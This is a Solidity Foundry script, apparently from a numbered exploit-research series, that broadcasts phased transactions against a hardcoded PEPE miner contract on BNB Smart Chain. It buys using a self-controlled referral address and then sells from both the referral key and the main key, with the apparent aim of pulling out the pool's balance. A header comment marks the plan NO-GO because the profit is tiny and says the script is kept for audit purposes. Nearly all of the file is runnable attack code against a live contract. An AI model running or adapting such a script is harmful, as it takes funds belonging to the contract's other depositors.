// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

interface Vm187 {
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, address defaultValue) external view returns (address);
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
    function envString(string calldata name) external view returns (string memory);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

interface IPepeMiner187 {
    function buyPepes(address ref) external payable;
    function sellPepes() external;
    function getBalance() external view returns (uint256);
    function getMyPepes(address adr) external view returns (uint256);
    function getMyMiners(address adr) external view returns (uint256);
}

/// @notice EX-187 Miner PEPE per-phase Foundry broadcast script (BSC chain 56).
///         VERDICT NO-GO: 7-day path net ~$0.40; best 30-day path ~$0.62 < $5;
///         hard cap = miner pool balance 0.001902993553 BNB (~$0.87).
///         This script is provided for auditability/reproducibility only.
/// Env: RPC_URL, PRIVATE_KEY (main EOA A / broadcast), REF_ADDRESS, REF_PRIVATE_KEY (R for refSell),
///      DRY_RUN=1 default, PHASE=plan|buy|refSell|sell, DEPOSIT_WEI (optional; default floor(pool/2)).
contract EX187Phases {
    Vm187 constant vm = Vm187(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant MINER = 0x93Fb89601B5C3253b50c8d650C11bDfe5FB7EE3F;

    event Phase(uint256 indexed step, address target, uint256 value, string label);

    function run() external {
        bool dryRun = vm.envOr("DRY_RUN", uint256(1)) != 0;
        string memory phase = vm.envOr("PHASE", string("plan"));
        string memory rpc = vm.envString("RPC_URL");
        emit Phase(0, address(0), block.chainid, rpc);
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        address ref = vm.envOr("REF_ADDRESS", address(0));
        uint256 pool = IPepeMiner187(MINER).getBalance();
        uint256 dep = vm.envOr("DEPOSIT_WEI", uint256(0));
        if (dep == 0) dep = pool / 2;
        emit Phase(1, MINER, pool, "miner_pool_balance_wei");
        emit Phase(2, MINER, dep, "planned_deposit_wei");
        emit Phase(3, MINER, IPepeMiner187(MINER).getMyPepes(msg.sender), "caller_pending_pepes");

        if (dryRun || _eq(phase, "plan")) {
            emit Phase(4, 0x0E7F2229F4741a2Df3EC47c341D3605e2a984F7d, 0, "NO_GO_profit_below_5usd_and_7day_lock");
            require(dryRun, "plan is dry-run only");
            return;
        }
        require(block.chainid == 56, "BSC chain 56 required");
        if (_eq(phase, "buy")) {
            require(pk != 0 && ref != address(0), "PRIVATE_KEY and REF_ADDRESS required");
            require(pool > 0, "pool empty");
            vm.startBroadcast(pk);
            IPepeMiner187(MINER).buyPepes{value: dep}(ref);
            vm.stopBroadcast();
        } else if (_eq(phase, "refSell")) {
            uint256 rpk = vm.envOr("REF_PRIVATE_KEY", uint256(0));
            require(rpk != 0, "REF_PRIVATE_KEY required for refSell");
            vm.startBroadcast(rpk);
            IPepeMiner187(MINER).sellPepes();
            vm.stopBroadcast();
        } else if (_eq(phase, "sell")) {
            require(pk != 0, "PRIVATE_KEY required");
            vm.startBroadcast(pk);
            IPepeMiner187(MINER).sellPepes();
            vm.stopBroadcast();
        } else {
            revert("unknown PHASE");
        }
    }

    function _eq(string memory a, string memory b) internal pure returns (bool) {
        return keccak256(bytes(a)) == keccak256(bytes(b));
    }
}
